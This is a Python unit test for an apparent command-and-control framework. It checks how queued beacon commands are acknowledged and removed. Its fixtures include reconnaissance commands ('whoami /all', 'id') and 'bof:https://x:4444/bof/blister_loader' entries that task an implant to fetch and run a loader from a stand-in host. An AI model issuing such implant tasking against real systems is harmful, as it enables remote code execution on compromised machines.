"""Shared queue ack helper and public verb_policy API."""

from __future__ import annotations

from core.queue_ack import ack_index, remove_acked


def test_ack_index_exact_prefix_id_and_removal():
    queue = ["whoami /all", "bof:https://x:4444/bof/blister_loader --arg", "id"]
    assert ack_index(queue, "whoami /all") == 0
    assert ack_index(queue, "bof:https://x:4444/bof/blister_loader") == 1
    assert ack_index(queue, "id") == 2
    assert ack_index(queue, "") == -1
    assert ack_index(queue, "missing") == -1
    rich = [
        {"id": "c1", "command": "whoami"},
        {"id": "c2", "command": "bof:https://x/bof/loader --x"},
    ]
    assert ack_index(rich, "whoami") == 0
    assert ack_index(rich, "bof:https://x/bof/loader") == 1
    assert ack_index(rich, "whoami", command_id="c2") == 1
    remaining, removed = remove_acked(rich, "whoami")
    assert len(remaining) == 1 and remaining[0]["id"] == "c2"
    assert removed["id"] == "c1"
    same, none = remove_acked(remaining, "missing")
    assert same == remaining and none is None


def test_beacon_store_and_server_delegate_to_shared_ack(tmp_path, monkeypatch):
    from lazyc2.beacons.store import BeaconStore
    from modules import lazybeacon_server
    from modules.lazybeacon_server import _ack_command, _read_queue

    queue_path = tmp_path / "cmd_beacon_b1.json"
    queue_path.write_text('["bof:https://x/bof/blister_loader --arg", "whoami"]', encoding="utf-8")
    config = {"SESSIONS_DIR": str(tmp_path)}
    assert _ack_command(config, "beacon_b1", "bof:https://x/bof/blister_loader") is True
    assert _read_queue(queue_path) == ["whoami"]

    class _Store(BeaconStore):
        def __init__(self):
            self._path = queue_path

        def queue_path(self, client_id):
            return self._path

        def load_queue(self, client_id):
            return ["bof:https://x/bof/blister_loader --arg", "whoami"]

        def save_queue(self, client_id, queue):
            self._path.write_text(__import__("json").dumps(queue), encoding="utf-8")
            return True

    store = _Store()
    assert store.ack("beacon_b1", "bof:https://x/bof/blister_loader") is True
    assert __import__("json").loads(queue_path.read_text(encoding="utf-8")) == ["whoami"]
    del lazybeacon_server

